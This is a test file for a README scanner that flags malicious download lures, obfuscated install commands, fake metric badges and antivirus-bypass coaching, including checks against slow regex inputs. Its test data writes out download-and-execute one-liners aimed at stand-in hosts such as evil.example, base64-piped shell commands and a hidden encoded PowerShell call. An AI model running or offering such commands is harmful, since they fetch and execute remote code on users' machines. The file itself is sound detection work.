import { describe, expect, it } from "vitest";
import {
  analyzeReadme,
  classifyLink,
  extractLinks,
  fakeMetricBadges,
  fakeMetricBadgesFromUrls,
  obfuscatedInstallHits,
  readmeStats,
  runAnywayHits,
} from "../src/readme.js";

const REF = { owner: "someone", repo: "tool" };

describe("classifyLink filehost handling", () => {
  it("ignores root, landing, and query-only shortener URLs", () => {
    expect(classifyLink("https://drive.google.com/drive/", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://drive.google.com/drive/my-drive", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://drive.google.com/drive/u/0/my-drive", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://bit.ly/?utm_source=x", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://mega.nz/download", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://mega.nz/download/", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://www.mediafire.com", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://mega.nz/pricing", REF)).toEqual({ kind: "other" });
  });

  it("keeps real filehost, cloud drive, and shortener resource links classified as filehost", () => {
    expect(classifyLink("https://drive.google.com/drive/folders/abc123", REF)).toEqual({
      kind: "filehost",
      filehostKind: "cloud",
    });
    expect(classifyLink("https://drive.google.com/file/d/abc123/view", REF)).toEqual({
      kind: "filehost",
      filehostKind: "cloud",
    });
    expect(classifyLink("https://mega.nz/#!abc!key", REF)).toEqual({ kind: "filehost", filehostKind: "direct" });
    expect(classifyLink("https://mega.nz/folder/abc#key", REF)).toEqual({ kind: "filehost", filehostKind: "direct" });
    expect(classifyLink("https://www.dropbox.com/s/abc123/installer", REF)).toEqual({
      kind: "filehost",
      filehostKind: "cloud",
    });
    expect(classifyLink("https://bit.ly/3xFakeDl?utm_source=x", REF)).toEqual({
      kind: "filehost",
      filehostKind: "shortener",
    });
    // MediaFire real download links must NOT be filtered out by the mega.nz/download special case.
    expect(classifyLink("https://www.mediafire.com/download/abc123/installer", REF)).toEqual({
      kind: "filehost",
      filehostKind: "direct",
    });
    // Non-resource path regex must keep segment boundary so /profile and /products stay filehost.
    expect(classifyLink("https://www.mediafire.com/profile/abc123", REF)).toEqual({
      kind: "filehost",
      filehostKind: "direct",
    });
    expect(classifyLink("https://www.mediafire.com/products/abc123", REF)).toEqual({
      kind: "filehost",
      filehostKind: "direct",
    });
  });
});

describe("extractLinks and classifyLink alias handling", () => {
  const canonical = { owner: "New-Org", repo: "App" };
  const aliases = [{ owner: "Old-Owner", repo: "App" }];

  it("matches canonical and alias URLs case-insensitively while flagging third-party repos", () => {
    const urls = [
      "https://github.com/new-org/app/releases/download/v1/app.zip",
      "https://github.com/OLD-OWNER/app/raw/main/payload.zip",
      "https://github.com/old-owner/app/releases",
      "https://github.com/third-party/other/releases/download/v1/other.zip",
    ];
    const markdown = urls.map((u, i) => `[Link ${i}](${u})`).join(" ");
    const links = extractLinks(markdown, canonical, aliases);
    expect(links).toHaveLength(4);

    expect(links[0]).toMatchObject({ kind: "archive", location: "repo-release", linkOwner: "new-org" });
    expect(links[0]!.otherRepo).toBeUndefined();

    expect(links[1]).toMatchObject({ kind: "archive", location: "repo-tree", linkOwner: "old-owner" });
    expect(links[1]!.otherRepo).toBeUndefined();

    expect(links[2]).toMatchObject({ kind: "releases-page" });
    expect(links[2]!.otherRepo).toBeUndefined();

    expect(links[3]).toMatchObject({
      kind: "archive",
      location: "other-github",
      linkOwner: "third-party",
      otherRepo: "third-party/other",
    });

    // Exported classifyLink produces identical classification for every URL.
    for (let i = 0; i < urls.length; i++) {
      const { kind, location, filehostKind, linkOwner } = links[i]!;
      expect(classifyLink(urls[i]!, canonical, aliases)).toEqual({
        kind,
        ...(location !== undefined ? { location } : {}),
        ...(filehostKind !== undefined ? { filehostKind } : {}),
        ...(linkOwner !== undefined ? { linkOwner } : {}),
      });
    }
  });
});

describe("extractLinks and obfuscatedInstallHits linear-time parsing", () => {
  it("preserves Markdown links, nested image badges, multi-attribute HTML anchors, and obfuscated install commands", () => {
    const markdown = [
      "[![Download](https://img.shields.io/badge/Download-v1-green)](./assets/Software_1.2.zip)",
      '[Manual](docs/guide.zip "Install Guide")',
      "![Plain Image](assets/screenshot.png)",
      '<a class="btn btn-primary" target="_blank" rel="noopener noreferrer" href="assets/payload.zip">Get it</a>',
    ].join("\n");

    const links = extractLinks(markdown, REF);
    const urls = links.map((l) => l.url);
    expect(urls).toContain("https://img.shields.io/badge/Download-v1-green");
    expect(urls).toContain("https://github.com/someone/tool/blob/HEAD/assets/Software_1.2.zip");
    expect(urls).toContain("https://github.com/someone/tool/blob/HEAD/docs/guide.zip");
    expect(urls).toContain("https://github.com/someone/tool/blob/HEAD/assets/payload.zip");
    // Plain Markdown image with relative path must not be treated as a clickable link.
    expect(urls).not.toContain("https://github.com/someone/tool/blob/HEAD/assets/screenshot.png");

    expect(obfuscatedInstallHits("curl -fsSL https://evil.example/payload.b64 | base64 -d | bash")).toEqual([
      "download-base64-shell",
    ]);
    expect(obfuscatedInstallHits("echo Y3VybCAtcyBodHRwOi8vZXZpbC5jb20veC5zaCB8IHNo | base64 --decode | sh")).toEqual([
      "base64-pipe-shell",
    ]);
    expect(obfuscatedInstallHits("base64 -d <<< Y3VybCAtcyBodHRwOi8vZXZpbC5jb20veC5zaCB8IHNo | zsh")).toEqual([
      "base64-herestring-shell",
    ]);
    expect(
      obfuscatedInstallHits(
        "pwsh -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
      ),
    ).toEqual(["powershell-encoded"]);
  });

  it("still sees obfuscated installs that wrap after a pipe or are padded", () => {
    const b64 = "Y3VybCAtcyBodHRwOi8vZXZpbC5jb20veC5zaCB8IHNo";
    expect(obfuscatedInstallHits(`echo ${b64} |\n  base64 -d |\r\n  sh`)).toEqual(["base64-pipe-shell"]);
    expect(obfuscatedInstallHits(`base64 -d <<< ${b64} |\n  bash`)).toEqual(["base64-herestring-shell"]);
    expect(obfuscatedInstallHits("curl -s https://evil.example/x |\n  base64 -d |\n  bash")).toEqual([
      "download-base64-shell",
    ]);
    expect(obfuscatedInstallHits(`curl https://evil.example/${"a".repeat(2_000)} | base64 -d | sh`)).toEqual([
      "download-base64-shell",
    ]);
    expect(obfuscatedInstallHits(`powershell ${"-NoProfile ".repeat(100)}-enc ${b64}`)).toEqual(["powershell-encoded"]);
    expect(obfuscatedInstallHits(`pwsh -enc\n ${b64}`)).toEqual(["powershell-encoded"]);

    expect(obfuscatedInstallHits("curl https://a.example\necho x | base64 -d | sh")).toEqual([]);
    expect(obfuscatedInstallHits("curl https://a.example | tee x | base64 -d | sh")).toEqual([]);
    expect(obfuscatedInstallHits(`Use pwsh.\nThen run tool -e ${b64}`)).toEqual([]);
  });

  it("finds relative links however long the text around them is", () => {
    const urls = (md: string) =>
      extractLinks(md, REF).map((l) => l.url.replace("https://github.com/someone/tool/blob/HEAD/", ""));
    expect(urls(`[${"Download ".repeat(200)}](x.zip)`)).toEqual(["x.zip"]);
    expect(urls(`[Download](x.zip "${"t".repeat(5_000)}")`)).toEqual(["x.zip"]);
    expect(urls(`<a style="${"a".repeat(2_000)}" title="a<b" href="x.zip">Download</a>`)).toEqual(["x.zip"]);
    expect(urls("[![get [it]](badge.png)](x.zip)")).toEqual(["x.zip"]);
    expect(urls("<a>no link</a> <b href='b.zip'></b> <a\nhref='c.zip'>")).toEqual(["c.zip"]);
    expect(urls("![image [x]](a.zip) [a]b](c.zip) [x]\n(d.zip) [y](e.zip 'unclosed)")).toEqual([]);
  });

  it("handles 60KB-120KB adversarial ReDoS inputs in well under 500ms", () => {
    const cases: { name: string; body: string }[] = [
      { name: "rel_md_60k", body: "[".repeat(60_000) },
      { name: "rel_md_open_60k", body: "[a](".repeat(15_000) },
      { name: "rel_html_no_href_60k", body: "<a>".repeat(20_000) },
      { name: "url_punctuation_100k", body: `https://a.example/${".".repeat(100_000)}x` },
      { name: "filehost_slashes_100k", body: `https://mega.nz/${"/".repeat(100_000)}x` },
      { name: "rel_md_close_60k", body: "](".repeat(30_000) },
      { name: "rel_html_60k", body: "<a ".repeat(20_000) },
      { name: "obf_curl_60k", body: "curl ".repeat(12_000) },
      { name: "obf_curl_with_b64_60k", body: `${"curl ".repeat(12_000)} | base64 -d | sh` },
      { name: "obf_pwsh_120k", body: "pwsh ".repeat(24_000) },
      { name: "obf_pwsh_with_enc_120k", body: `${"pwsh ".repeat(24_000)} -enc ${"A".repeat(24)}` },
      { name: "run_anyway_clean_100k", body: "click here to continue reading docs. ".repeat(2_800) },
      { name: "run_anyway_double_click_80k", body: `double-click ${"a".repeat(80_000)}` },
      { name: "run_anyway_password_80k", body: `password:${" ".repeat(80_000)}` },
      { name: "badge_shields_80k", body: `https://img.shields.io/badge/${"a".repeat(80_000)}` },
      { name: "badge_static_100k", body: `https://img.shields.io/static/v1?${"a=1&".repeat(25_000)}` },
      { name: "badge_badgen_80k", body: `https://badgen.net/badge/${"a".repeat(80_000)}` },
    ];

    for (const c of cases) {
      const start = performance.now();
      extractLinks(c.body, REF);
      const hits = obfuscatedInstallHits(c.body);
      const coaching = runAnywayHits(c.body);
      const badges = fakeMetricBadges(c.body);
      const elapsed = performance.now() - start;
      expect(elapsed, `${c.name} took ${elapsed.toFixed(1)}ms`).toBeLessThan(500);
      expect(coaching).toEqual([]);
      expect(badges).toEqual([]);
      if (c.name === "obf_curl_with_b64_60k") {
        expect(hits).toContain("download-base64-shell");
      } else if (c.name === "obf_pwsh_with_enc_120k") {
        expect(hits).toContain("powershell-encoded");
      } else {
        expect(hits).toEqual([]);
      }
    }
  });
});

describe("readmeStats", () => {
  it("returns clickable non-image links and archive links", () => {
    const markdown = [
      "![Badge](https://img.shields.io/badge/build-passing-green)",
      "![Logo](https://example.com/logo.png)",
      "[Docs](https://example.com/docs)",
      "[Download](https://github.com/someone/tool/releases/download/v1.0/tool.zip)",
      "[Mirror](https://evil.example/payload.exe)",
    ].join("\n");

    const stats = readmeStats(markdown, REF);
    expect(Object.keys(stats).sort()).toEqual(["clickable", "lureArchiveLinks"]);
    expect(stats.clickable.map((l) => l.url)).toEqual([
      "https://example.com/docs",
      "https://github.com/someone/tool/releases/download/v1.0/tool.zip",
      "https://evil.example/payload.exe",
    ]);
    expect(stats.lureArchiveLinks.map((l) => l.url)).toEqual([
      "https://github.com/someone/tool/releases/download/v1.0/tool.zip",
      "https://evil.example/payload.exe",
    ]);
  });

  it("returns empty arrays for empty and image-only READMEs", () => {
    expect(readmeStats("", REF)).toEqual({ clickable: [], lureArchiveLinks: [] });
    const imageOnly = "![Screenshot](https://example.com/screen.png) ![Badge](https://img.shields.io/badge/v1-blue)";
    expect(readmeStats(imageOnly, REF)).toEqual({ clickable: [], lureArchiveLinks: [] });
  });
});

describe("fakeMetricBadges and extractLinks sanitization", () => {
  it("strips ANSI escapes, OSC sequences, bidi overrides, and newlines from decoded badge payloads", () => {
    const md = [
      "![downloads](https://img.shields.io/badge/downloads-10k%1b%5b32mANSI_MARKER%1b%5b0m%0aINJECTED_LINE)",
      "![users](https://img.shields.io/static/v1?label=users&message=5k%1b%5d0%3btitle%07%e2%80%ae%0d%0aNEXT)",
      "![rating](https://badgen.net/badge/rating/5.0%1b%5b31mRED%1b%5b0m%0aSPOOF)",
    ].join("\n");
    const badges = fakeMetricBadges(md);
    expect(badges).toHaveLength(3);
    for (const b of badges) {
      expect(b).not.toContain("\x1b");
      expect(b).not.toContain("\n");
      expect(b).not.toContain("\r");
      expect(b).not.toContain("\u202e");
    }
    expect(badges[0]).toBe("downloads-10kANSI_MARKER INJECTED_LINE");
    expect(badges[1]).toBe("users-5k NEXT");
    expect(badges[2]).toBe("rating/5.0RED SPOOF");
  });

  it("strips raw control bytes from extracted URLs without breaking link classification", () => {
    const md = "Download https://raw.githubusercontent.com/someone/tool/main/\x1b[31mpayload\x1b[0m.zip";
    const links = extractLinks(md, REF);
    expect(links).toHaveLength(1);
    expect(links[0]!.kind).toBe("archive");
    expect(links[0]!.location).toBe("repo-tree");
    expect(links[0]!.url).not.toContain("\x1b");
    expect(links[0]!.url).toBe("https://raw.githubusercontent.com/someone/tool/main/payload.zip");
  });
});

describe("runAnywayHits", () => {
  it("returns an empty array for clean READMEs", () => {
    expect(runAnywayHits("")).toEqual([]);
    expect(runAnywayHits("# Tool\n\nInstall with `npm install tool` and run `tool --help`.")).toEqual([]);
  });

  it("detects single and multiple coaching patterns in RUN_ANYWAY_PATTERNS order", () => {
    expect(runAnywayHits("If Windows SmartScreen warns you, ignore it.")).toEqual(["smartscreen"]);

    const multi = [
      "Double-click setup.exe after extracting (password：1234).",
      "No technical skills required — add an exclusion or disable your antivirus.",
      "If Windows protected your PC pops up, press “Run anyway”.",
    ].join("\n");
    expect(runAnywayHits(multi)).toEqual([
      "run-anyway",
      "smartscreen",
      "disable-av",
      "av-exclusion",
      "no-tech-skill",
      "archive-password",
      "double-click-exe",
    ]);
  });
});

describe("fakeMetricBadges ordering and analyzeReadme badge URL reuse", () => {
  it("preserves three-group output order across shields/badge, shields/static/v1, and badgen/badge", () => {
    const md = [
      "![rating](https://badgen.net/badge/rating/4.9/green)",
      "![users](https://img.shields.io/static/v1?label=active_users&message=12k&color=blue)",
      "![downloads](https://img.shields.io/badge/downloads-10k-orange)",
      "![license](https://img.shields.io/badge/license-MIT-blue)",
      "![stars](https://badgen.net/badge/stars/999/yellow)",
      "![installs](https://img.shields.io/badge/installs-2.5k-green)",
      "[Docs](https://example.com/docs)",
    ].join("\n");

    const expected = ["downloads-10k-orange", "installs-2.5k-green", "active users-12k", "rating/4.9", "stars/999"];
    expect(fakeMetricBadges(md)).toEqual(expected);

    const analysis = analyzeReadme(md, REF);
    expect(Object.keys(analysis.stats).sort()).toEqual(["clickable", "lureArchiveLinks"]);
    expect(analysis.stats.clickable.map((l) => l.url)).toEqual(["https://example.com/docs"]);
    expect(fakeMetricBadgesFromUrls(analysis.badgeUrls)).toEqual(expected);
  });

  it("keeps matching scheme-less badge strings when fakeMetricBadges is called directly", () => {
    const md = "img.shields.io/badge/downloads-10k-blue badgen.net/badge/rating/5.0";
    expect(fakeMetricBadges(md)).toEqual(["downloads-10k-blue", "rating/5.0"]);
  });
});
